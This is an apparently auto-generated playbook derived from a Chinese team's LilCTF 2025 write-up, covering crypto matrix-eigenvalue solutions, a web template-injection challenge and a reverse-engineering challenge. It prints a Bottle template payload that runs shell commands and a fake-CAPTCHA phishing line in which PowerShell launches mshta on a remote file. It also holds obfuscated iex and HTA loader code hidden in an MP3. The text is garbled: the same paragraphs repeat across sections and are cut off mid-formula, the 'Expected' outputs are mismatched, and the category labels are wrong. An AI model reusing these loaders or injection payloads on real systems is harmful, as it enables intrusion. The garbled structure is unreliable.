# LilCTF 2025 非官方题解暨吐槽（TeamKIC 篇）

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FEC1E003D47351A6`
> Repository: Lil-House/LilCTF-2025
> Original path: players-writeup/TeamKIC/README.md
> Source: https://github.com/Lil-House/LilCTF-2025/blob/edc97b93dfd2835a3de33409556141894865a0f8/players-writeup/TeamKIC/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `aes`
**Platform:** LilCTF 2025
**Difficulty:** 

## Description

解题者：KLEk 提交时间：2025-08-15 12:34:08 (UTC+8) → #378 in 618 solves 完全没什么可说的，我只是做了“是谁没有阅读参赛须知”这么一道题。甚至某种意义上我还是拖后腿的那位。 flag就在题干那里，我看见了就复制、点提交，这有什么可说的呢？

## Concept

解题者：KLEk 提交时间：2025-08-15 12:34:08 (UTC+8) → #378 in 618 solves 完全没什么可说的，我只是做了“是谁没有阅读参赛须知”这么一道题。甚至某种意义上我还是拖后腿的那位。 flag就在题干那里，我看见了就复制、点提交，这有什么可说的呢？

## Objective

Reproduce the documented solution for LilCTF 2025 非官方题解暨吐槽（TeamKIC 篇） and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- \[misc\] 是谁没有阅读参赛须知？
- \[crypto\] ez_math
- \[crypto\] ez_math (command 2)
- \[crypto\] ez_math (command 3)

## Tools

curl, python, pwntools, file, zsteg, pycryptodome, z3, fpylll

## Phases

### analysis: \[misc\] 是谁没有阅读参赛须知？

解题者：KLEk 提交时间：2025-08-15 12:34:08 (UTC+8) → #378 in 618 solves 完全没什么可说的，我只是做了“是谁没有阅读参赛须知”这么一道题。甚至某种意义上我还是拖后腿的那位。 flag就在题干那里，我看见了就复制、点提交，这有什么可说的呢？

Documented artifact:
所有题目 flag 字符串的形式为 <REDACTED_FLAG>，请提交包含 <REDACTED_FLAG>

### analysis: \[crypto\] ez_math

解题者：Ishisashi 提交时间：2025-08-15 15:19:09 (UTC+8) → #252 in 353 solves 令 $A=\left\[\<REDACTED_FLAG>v\_{11}&v\_{12}\cr v\_{21}&v\_{22}\<REDACTED_FLAG>\right\]$，则： $\det A=v\_{11}v\_{22}-v\_{12}v\_{21}$ $A^{-1}=(\det A)^{-1}\left\[\<REDACTED_FLAG>v\_{22}&-v\_{12}\cr-v\_{21}&v\_{11}\<REDACTED_FLAG>\right\]$ $B=\left\[\<REDACTED_FLAG>\lambda\_1v\_{11}&\lambda\_1v\_{12}\cr\lambda\_2v\_{21}&\lambda\_2v\_{22}\<REDACTED_FLAG>\right\]=\left\[\<REDACTED_FLAG>\lambda\_1&0\cr0&\lambda\_2\<REDACTED_FLAG>\right\]A$ $\<REDACTED_FLAG>C=A^

Documented artifact:
F = FiniteField[9620154777088870694266521670168986508003314866222315790126552504304846236696183733266828489404860276326158191906907396234236947215466295418632056113826161]
mat = {{F[7062910478232783138765983170626687981202937184255408287607971780139482616525215270216675887321965798418829038273232695370210503086491228434856538620699645], F[7096268905956462643320137667780334763649635657732499491108171622164208662688609295607684620630301031789132814209784948222802930089030287484015336757787801]}, {F[7341430053606172329602911405905754386729224669425325419124733847060694853483825396200841609125574923525535532184467150746385826443392039086079562905059808], F[2557244298856087555500538499542298526800377681966907502518580724165363620170968463050152602083665991230143669519866828587671059318627542153367879596260872]}}
Solve[x^2-(mat[[1]][[1]]+mat[[2]][[2]])x+Det[mat] == 0, x]

**Expected:** {{x->310431440615324582056084165589022472378402725080813836002613},{x->461081882199191304136043558055592717274072444511548267131743}}

### analysis: \[crypto\] ez_math (command 2)

解题者：Ishisashi 提交时间：2025-08-15 15:19:09 (UTC+8) → #252 in 353 solves 令 $A=\left\[\<REDACTED_FLAG>v\_{11}&v\_{12}\cr v\_{21}&v\_{22}\<REDACTED_FLAG>\right\]$，则： $\det A=v\_{11}v\_{22}-v\_{12}v\_{21}$ $A^{-1}=(\det A)^{-1}\left\[\<REDACTED_FLAG>v\_{22}&-v\_{12}\cr-v\_{21}&v\_{11}\<REDACTED_FLAG>\right\]$ $B=\left\[\<REDACTED_FLAG>\lambda\_1v\_{11}&\lambda\_1v\_{12}\cr\lambda\_2v\_{21}&\lambda\_2v\_{22}\<REDACTED_FLAG>\right\]=\left\[\<REDACTED_FLAG>\lambda\_1&0\cr0&\lambda\_2\<REDACTED_FLAG>\right\]A$ $\<REDACTED_FLAG>C=A^

```python
>>> long_to_bytes(310431440615324582056084165589022472378402725080813836002613)
b'1t_wa5_the_w0rst_of_t1me5'
>>> long_to_bytes(461081882199191304136043558055592717274072444511548267131743)
b'It_w4s_the_be5t_of_times_'
```

**Expected:** {{x->310431440615324582056084165589022472378402725080813836002613},{x->461081882199191304136043558055592717274072444511548267131743}}

### analysis: \[crypto\] ez_math (command 3)

解题者：Ishisashi 提交时间：2025-08-15 15:19:09 (UTC+8) → #252 in 353 solves 令 $A=\left\[\<REDACTED_FLAG>v\_{11}&v\_{12}\cr v\_{21}&v\_{22}\<REDACTED_FLAG>\right\]$，则： $\det A=v\_{11}v\_{22}-v\_{12}v\_{21}$ $A^{-1}=(\det A)^{-1}\left\[\<REDACTED_FLAG>v\_{22}&-v\_{12}\cr-v\_{21}&v\_{11}\<REDACTED_FLAG>\right\]$ $B=\left\[\<REDACTED_FLAG>\lambda\_1v\_{11}&\lambda\_1v\_{12}\cr\lambda\_2v\_{21}&\lambda\_2v\_{22}\<REDACTED_FLAG>\right\]=\left\[\<REDACTED_FLAG>\lambda\_1&0\cr0&\lambda\_2\<REDACTED_FLAG>\right\]A$ $\<REDACTED_FLAG>C=A^

Documented artifact:
<REDACTED_FLAG>

**Expected:** {{x->310431440615324582056084165589022472378402725080813836002613},{x->461081882199191304136043558055592717274072444511548267131743}}

### analysis: \[crypto\] mid_math

解题者：Ishisashi 提交时间：2025-08-15 16:28:32 (UTC+8) → #61 in 202 solves 这次可是五阶方阵，不能再爆算了。 令 $T=\left\[\<REDACTED_FLAG>a&0&0&0&0\cr0&b&0&0&0\cr0&0&c&0&0\cr0&0&0&d&0\cr0&0&0&0&0\<REDACTED_FLAG>\right\]$，则： $B=TA$ $C=A^{-1}B=A^{-1}TA$ $D=C^\text{key}=\left(A^{-1}TA\right)^\text{key}=A^{-1}T^\text{key}A$ ……我怎么觉得 $A^{-1}TA$ 这种形式有点眼熟？哦，$C$ 和 $T$ 是相似矩阵。而 $T$ 又是个对角矩阵，所以主对角线上就是 $C$ 的特征值！ 难怪「ez_math」出现了 $\lambda$，原来 Flag 的两半就是 $C$ 的特征值啊。那个一元二次方程就是 $C$ 的特征方程。 回到本题。$C$ 的特征值是 $a$、$b$、$c$、$d$、$0$，那 $D$ 的特征值自然是 $a^\text{k

Documented artifact:
F = FiniteField[14668080038311483271]
matC = {{F[11315841881544731102], F[2283439871732792326], F[6800685968958241983], F[6426158106328779372], F[9681186993951502212]}, {F[4729583429936371197], F[9934441408437898498], F[12454838789798706101], F[1137624354220162514], F[8961427323294527914]}, {F[12212265161975165517], F[8264257544674837561], F[10531819068765930248], F[4088354401871232602], F[14653951889442072670]}, {F[6045978019175462652], F[11202714988272207073], F[13562937263226951112], F[6648446245634067896], F[13902820281072641413]}, {F[1046075193917103481], F[3617988773170202613], F[3590111338369894405], F[2646640112163975771], F[5966864698750134707]}}
matD = {{F[1785348659555163021], F[3612773974290420260], F[8587341808081935796], F[4393730037042586815], F[10490463205723658044]}, {F[10457678631610076741], F[1645527195687648140], F[13013316081830726847], F[12925223531522879912], F[5478687620744215372]}, {F[9878636900393157276], F[13274969755872629366], F

**Expected:** {0,2524362820657834710,2915915082365181132,10741008122066331899,13548047239731931439}
{0,6321945571561295171,7126986745593039829,7805278355513795080,14219969811373602463}

### analysis: \[crypto\] mid_math (command 2)

解题者：Ishisashi 提交时间：2025-08-15 16:28:32 (UTC+8) → #61 in 202 solves 这次可是五阶方阵，不能再爆算了。 令 $T=\left\[\<REDACTED_FLAG>a&0&0&0&0\cr0&b&0&0&0\cr0&0&c&0&0\cr0&0&0&d&0\cr0&0&0&0&0\<REDACTED_FLAG>\right\]$，则： $B=TA$ $C=A^{-1}B=A^{-1}TA$ $D=C^\text{key}=\left(A^{-1}TA\right)^\text{key}=A^{-1}T^\text{key}A$ ……我怎么觉得 $A^{-1}TA$ 这种形式有点眼熟？哦，$C$ 和 $T$ 是相似矩阵。而 $T$ 又是个对角矩阵，所以主对角线上就是 $C$ 的特征值！ 难怪「ez_math」出现了 $\lambda$，原来 Flag 的两半就是 $C$ 的特征值啊。那个一元二次方程就是 $C$ 的特征方程。 回到本题。$C$ 的特征值是 $a$、$b$、$c$、$d$、$0$，那 $D$ 的特征值自然是 $a^\text{k

```python
>>> from Crypto.Util.number import *
>>> from Crypto.Cipher import AES
>>> from Crypto.Util.Padding import pad
>>> key = pad(long_to_bytes(5273966641785501202), 16)
>>> aes = AES.new(key, AES.MODE_ECB)
>>> aes.decrypt(b"\xcc]B:\xe8\xbc\x91\xe2\x93\xaa\x88\x17\xc4\xe5\x97\x87@\x0fd\xb5p\x81\x1e\x98,Z\xe1n`\xaf\xe0%:\xb7\x8aD\x03\xd2Wu5\xcd\xc4#m'\xa7\xa4\x80\x0b\xf7\xda8\x1b\x82k#\xc1gP\xbd/\xb5j")
b'<REDACTED_FLAG>\x15\x15\x15\x15\x15\x15\x15\x15\x15\x15\x15\x15\x15\x15\x15\x15\x15\x15\x15\x15\x15'
```

**Expected:** {0,2524362820657834710,2915915082365181132,10741008122066331899,13548047239731931439}
{0,6321945571561295171,7126986745593039829,7805278355513795080,14219969811373602463}

### analysis: \[crypto\] mid_math (command 3)

解题者：Ishisashi 提交时间：2025-08-15 16:28:32 (UTC+8) → #61 in 202 solves 这次可是五阶方阵，不能再爆算了。 令 $T=\left\[\<REDACTED_FLAG>a&0&0&0&0\cr0&b&0&0&0\cr0&0&c&0&0\cr0&0&0&d&0\cr0&0&0&0&0\<REDACTED_FLAG>\right\]$，则： $B=TA$ $C=A^{-1}B=A^{-1}TA$ $D=C^\text{key}=\left(A^{-1}TA\right)^\text{key}=A^{-1}T^\text{key}A$ ……我怎么觉得 $A^{-1}TA$ 这种形式有点眼熟？哦，$C$ 和 $T$ 是相似矩阵。而 $T$ 又是个对角矩阵，所以主对角线上就是 $C$ 的特征值！ 难怪「ez_math」出现了 $\lambda$，原来 Flag 的两半就是 $C$ 的特征值啊。那个一元二次方程就是 $C$ 的特征方程。 回到本题。$C$ 的特征值是 $a$、$b$、$c$、$d$、$0$，那 $D$ 的特征值自然是 $a^\text{k

Documented artifact:
<REDACTED_FLAG>

**Expected:** {0,2524362820657834710,2915915082365181132,10741008122066331899,13548047239731931439}
{0,6321945571561295171,7126986745593039829,7805278355513795080,14219969811373602463}

### analysis: \[web\] ez_bottle

解题者：RenzukaCtone 提交时间：2025-08-15 16:50:38 (UTC+8) → #102 in 206 solves 分析 .py。POST /upload 上传 ZIP 文件，远程端会将其解压至以生成的 MD5 命名的目录内。 此后 GET /view//，脚本会检测有害字符(串)，若检测通过将执行 template()。 诸如 {} os eval open 等关键词都无法通过检测。搜索 bottle.template 得知可以使用 % 开头来解释执行代码。exec 则用 subprocess.run 代替。 存为文本打包上传执行，最后 GET /static/233.txt 得到 flag。

```python
% import subprocess
% subprocess.run(["cat /flag | tee 233.txt"], shell=True)
% subprocess.run('cp 233.txt "./static/233.txt"', shell=True)
```

### analysis: \[misc\] v我50(R)MB

解题者：RenzukaCtone 提交时间：2025-08-15 17:09:07 (UTC+8) → #17 in 84 solves 访问靶机，F12，Chrome 上是可以显示一部分图像的。 文件头是 png，猜测是 Content-Length 导致传输提前终止。询问 ChatGPT 后，尝试进行分块传输： 删掉 output.bin 中 PNG 文件头之前的内容，得到完整图片。

```python
import socket

host = 'challenge.xinshi.fun'
port = 37292
request = b"GET /api/file/download/72ddc765-caf6-43e3-941e-eeddf924f8df HTTP/1.1\r\nHost: challenge.xinshi.fun\r\nConnection: close\r\n\r\n"
filename = "output.bin"

sock = socket.socket()
sock.connect((host, port))
sock.sendall(request)

with open(filename, "wb") as f:
    while True:
        chunk = sock.recv(4096)
        if not chunk:
            break
        f.write(chunk)

sock.close()
```

**Expected:** output.

### analysis: \[reverse\] 1'M no7 A rO6oT

解题者：Ishisashi 提交时间：2025-08-15 19:14:11 (UTC+8) → #28 in 102 solves 我愿称此题为俄罗斯套娃（ 直接按钓鱼网页的按钮，复制代码： Foobar2000 读不出元数据，但 MPC-HC 可以。不过封面看上去损毁了，而且 MediaInfo 也报「Bitstream synchronisation is lost」。 用 Audition 打开提示元数据损坏。 看来里面混入了 HTA 代码。元数据给了 Official audio file webpage，可以下到原始 MP3 档案。对比发现 \[0x2AD, 0x304) 和 \[0x70ED, 0xD7EC) 处插入了代码：

```bash
PS C:\Users\Ishisashi> ls \*i*\\\\\\\\\\\\\\\*2\msh*e

    目录: C:\Windows\System32

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----        2024/12/18     18:19          36864 mshta.exe
```

**Expected:** powershell . \*i*\\\\\\\\\\\\\\\*2\msh*e http://challenge.xinshi.fun:35287/Coloringoutomic_Host.mp3   http://challenge.xinshi.fun:35287/Coloringoutomic_Host.mp3 #     ✅ Ι am nοt a rοbοt: CAPTCHA Verification ID: 10086
...
iex  ([CHar]36+[CHar]68+[CHar]101+[CHar]98+[CHar]117+[CHar]103+[CHar]80+[CHar]114+[CHar]101+[CHar]102+[CHar]101+[CHar]114+[CHar]101+[CHar]110+[CHar]99+[CHar]101+[CHar]32+[CHar]61+[CHar]32+[CHar]36+[CHar]69+[CHar]114+[CHar]114+[CHar]111+[CHar]114+[CHar]65+[CHar]99+[CHar]116+[CHar]105+[CHar]111+[CHar]110+[CHar]80+[CHar]114+[CHar]101+[CHar]102+[CHar]101+[CHar]114+[CHar]101+[CHar]110+[CHar]99+[CHar]101+[CHar]32+[CHar]61+[CHar]32+[CHar]36+[CHar]86+[CHar]101+[CHar]114+[CHar]98+[CHar]111+[CHar]115+[CHar]101+[CHar]80+[CHar]114+[CHar]101+[CHar]102+[CHar]101+[CHar]114+[CHar]101+[CHar]110+[CHar]99+[CHar]101+[CHar]32+[CHar]61+[CHar]32+[CHar]36+[CHar]87+[CHar]97+[CHar]114+[CHar]110+[CHar]105+[CHar]110+[CHar]103+[CHar]80+[CHar]114+[CHar]101+[CHar]102+[CHar]101+[CHar]114+[CHar]101+[CHar]110+[CHar]99+[CHar]101+[CHar]32+[CHar]61+[CHar]32+[CHar]34+[CHar]83+[CHar]105+[CHar]108+[CHar]101+[CHar]110+[CHar]116+[CHar]108+[CHar]121+[CHar]67+[CHar]111+[CHar]110+[CHar]116+[CHar]105+[CHar]11

### analysis: \[reverse\] 1'M no7 A rO6oT (command 2)

解题者：Ishisashi 提交时间：2025-08-15 19:14:11 (UTC+8) → #28 in 102 solves 我愿称此题为俄罗斯套娃（ 直接按钓鱼网页的按钮，复制代码： Foobar2000 读不出元数据，但 MPC-HC 可以。不过封面看上去损毁了，而且 MediaInfo 也报「Bitstream synchronisation is lost」。 用 Audition 打开提示元数据损坏。 看来里面混入了 HTA 代码。元数据给了 Official audio file webpage，可以下到原始 MP3 档案。对比发现 \[0x2AD, 0x304) 和 \[0x70ED, 0xD7EC) 处插入了代码：

Documented artifact:
window.resizeTo(0, 0);window.moveTo(-9999, -9999); SK=102;UP=117;tV=110;Fx=99;nI=116;pV=105;wt=111;RV=32;wV=82;Rp=106;kz=81;CX=78;GH=40;PS=70;YO=86;kF=75;PO=113;QF=41;sZ=123;nd=118;Ge=97;sV=114;wl=104;NL=121;Ep=76;uS=98;Lj=103;ST=61;Ix=34;Im=59;Gm=101;YZ=109;Xj=71;Fi=48;dL=60;cX=46;ho=108;jF=43;Gg=100;aV=90;uD=67;Nj=83;US=91;tg=93;vx=45;xv=54;QB=49;WT=125;FT=55;yN=51;ff=44;it=50;NW=53;kX=57;zN=52;Mb=56;Wn=119;sC=65;Yp=88;FF=79;var SxhM = String.fromCharCode(SK,UP,tV,Fx,nI,pV,wt,tV,RV,pV,wt,wV,Rp,kz,CX,GH,PS,YO,kF,PO,QF,sZ,nd,Ge,sV,RV,wt,wl,NL,Ep,uS,Lj,ST,RV,Ix,Ix,Im,SK,wt,sV,RV,GH,nd,Ge,sV,RV,Gm,YZ,Xj,kF,RV,ST,RV,Fi,Im,Gm,YZ,Xj,kF,RV,dL,RV,PS,YO,kF,PO,cX,ho,Gm,tV,Lj,nI,wl,Im,RV,Gm,YZ,Xj,kF,jF,jF,QF,sZ,nd,Ge,sV,RV,tV,Gg,aV,uD,RV,ST,RV,Nj,nI,sV,pV,tV,Lj,cX,SK,sV,wt,YZ,uD,wl,Ge,sV,uD,wt,Gg,Gm,GH,PS,YO,kF,PO,US,Gm,YZ,Xj,kF,tg,RV,vx,RV,xv,Fi,QB,QF,Im,wt,wl,NL,Ep,uS,Lj,RV,ST,RV,wt,wl,NL,Ep,uS,Lj,RV,jF,RV,tV,Gg,aV,uD,WT,sV,Gm,nI,UP,sV,tV,RV,wt,wl,NL,Ep,uS,Lj,WT,Im,nd,Ge,sV,RV,wt,wl,NL,Ep,uS,Lj,RV,ST,RV,pV,wt,wV,Rp,kz,CX,GH,US,FT,QB,yN,ff,RV,FT,QB,it,ff,RV,FT,it,Fi,ff,RV,FT,Fi,it,ff,RV,FT,QB,NW,f

**Expected:** powershell . \*i*\\\\\\\\\\\\\\\*2\msh*e http://challenge.xinshi.fun:35287/Coloringoutomic_Host.mp3   http://challenge.xinshi.fun:35287/Coloringoutomic_Host.mp3 #     ✅ Ι am nοt a rοbοt: CAPTCHA Verification ID: 10086
...
iex  ([CHar]36+[CHar]68+[CHar]101+[CHar]98+[CHar]117+[CHar]103+[CHar]80+[CHar]114+[CHar]101+[CHar]102+[CHar]101+[CHar]114+[CHar]101+[CHar]110+[CHar]99+[CHar]101+[CHar]32+[CHar]61+[CHar]32+[CHar]36+[CHar]69+[CHar]114+[CHar]114+[CHar]111+[CHar]114+[CHar]65+[CHar]99+[CHar]116+[CHar]105+[CHar]111+[CHar]110+[CHar]80+[CHar]114+[CHar]101+[CHar]102+[CHar]101+[CHar]114+[CHar]101+[CHar]110+[CHar]99+[CHar]101+[CHar]32+[CHar]61+[CHar]32+[CHar]36+[CHar]86+[CHar]101+[CHar]114+[CHar]98+[CHar]111+[CHar]115+[CHar]101+[CHar]80+[CHar]114+[CHar]101+[CHar]102+[CHar]101+[CHar]114+[CHar]101+[CHar]110+[CHar]99+[CHar]101+[CHar]32+[CHar]61+[CHar]32+[CHar]36+[CHar]87+[CHar]97+[CHar]114+[CHar]110+[CHar]105+[CHar]110+[CHar]103+[CHar]80+[CHar]114+[CHar]101+[CHar]102+[CHar]101+[CHar]114+[CHar]101+[CHar]110+[CHar]99+[CHar]101+[CHar]32+[CHar]61+[CHar]32+[CHar]34+[CHar]83+[CHar]105+[CHar]108+[CHar]101+[CHar]110+[CHar]116+[CHar]108+[CHar]121+[CHar]67+[CHar]111+[CHar]110+[CHar]116+[CHar]105+[CHar]11

### analysis: \[reverse\] 1'M no7 A rO6oT (command 3)

解题者：Ishisashi 提交时间：2025-08-15 19:14:11 (UTC+8) → #28 in 102 solves 我愿称此题为俄罗斯套娃（ 直接按钓鱼网页的按钮，复制代码： Foobar2000 读不出元数据，但 MPC-HC 可以。不过封面看上去损毁了，而且 MediaInfo 也报「Bitstream synchronisation is lost」。 用 Audition 打开提示元数据损坏。 看来里面混入了 HTA 代码。元数据给了 Official audio file webpage，可以下到原始 MP3 档案。对比发现 \[0x2AD, 0x304) 和 \[0x70ED, 0xD7EC) 处插入了代码：

Documented artifact:
function ioRjQN(FVKq){var ohyLbg= "";for (var emGK = 0;emGK < FVKq.length; emGK++){var ndZC = String.fromCharCode(FVKq[emGK] - 601);ohyLbg = ohyLbg + ndZC}return ohyLbg};var ohyLbg = ioRjQN([713, 712, 720, 702, 715, 716, 705, 702, 709, 709, 647, 702, 721, 702, 633, 646, 720, 633, 650, 633, 646, 702, 713, 633, 686, 711, 715, 702, 716, 717, 715, 706, 700, 717, 702, 701, 633, 646, 711, 712, 713, 633, 637, 670, 671, 685, 670, 633, 662, 641, 692, 715, 702, 704, 702, 721, 694, 659, 659, 678, 698, 717, 700, 705, 702, 716, 641, 640, 698, 654, 698, 658, 699, 653, 658, 703, 699, 657, 698, 701, 699, 702, 699, 657, 702, 650, 658, 700, 699, 702, 698, 652, 698, 703, 698, 658, 699, 703, 699, 703, 702, 700, 702, 702, 702, 657, 698, 658, 698, 651, 699, 698, 703, 655, 658, 703, 699, 654, 699, 703, 699, 657, 698, 658, 698, 650, 658, 702, 698, 652, 698, 652, 699, 657, 658, 649, 658, 703, 699, 654, 699, 703, 658, 699, 657, 652, 658, 699, 703, 698, 703, 657, 658, 649, 658, 699, 698, 654, 698, 651, 698, 657, 698, 652, 699, 699, 699, 703, 658, 700, 698, 652, 699, 699, 698, 658, 699, 702, 658, 703, 698, 653, 698, 658, 698, 649, 698, 649, 658, 649, 699, 698, 703

**Expected:** powershell . \*i*\\\\\\\\\\\\\\\*2\msh*e http://challenge.xinshi.fun:35287/Coloringoutomic_Host.mp3   http://challenge.xinshi.fun:35287/Coloringoutomic_Host.mp3 #     ✅ Ι am nοt a rοbοt: CAPTCHA Verification ID: 10086
...
iex  ([CHar]36+[CHar]68+[CHar]101+[CHar]98+[CHar]117+[CHar]103+[CHar]80+[CHar]114+[CHar]101+[CHar]102+[CHar]101+[CHar]114+[CHar]101+[CHar]110+[CHar]99+[CHar]101+[CHar]32+[CHar]61+[CHar]32+[CHar]36+[CHar]69+[CHar]114+[CHar]114+[CHar]111+[CHar]114+[CHar]65+[CHar]99+[CHar]116+[CHar]105+[CHar]111+[CHar]110+[CHar]80+[CHar]114+[CHar]101+[CHar]102+[CHar]101+[CHar]114+[CHar]101+[CHar]110+[CHar]99+[CHar]101+[CHar]32+[CHar]61+[CHar]32+[CHar]36+[CHar]86+[CHar]101+[CHar]114+[CHar]98+[CHar]111+[CHar]115+[CHar]101+[CHar]80+[CHar]114+[CHar]101+[CHar]102+[CHar]101+[CHar]114+[CHar]101+[CHar]110+[CHar]99+[CHar]101+[CHar]32+[CHar]61+[CHar]32+[CHar]36+[CHar]87+[CHar]97+[CHar]114+[CHar]110+[CHar]105+[CHar]110+[CHar]103+[CHar]80+[CHar]114+[CHar]101+[CHar]102+[CHar]101+[CHar]114+[CHar]101+[CHar]110+[CHar]99+[CHar]101+[CHar]32+[CHar]61+[CHar]32+[CHar]34+[CHar]83+[CHar]105+[CHar]108+[CHar]101+[CHar]110+[CHar]116+[CHar]108+[CHar]121+[CHar]67+[CHar]111+[CHar]110+[CHar]116+[CHar]105+[CHar]11

## Source

- Repository: `Lil-House/LilCTF-2025`
- Path: `players-writeup/TeamKIC/README.md`
- Commit: `edc97b93dfd2835a3de33409556141894865a0f8`
- URL: https://github.com/Lil-House/LilCTF-2025/blob/edc97b93dfd2835a3de33409556141894865a0f8/players-writeup/TeamKIC/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
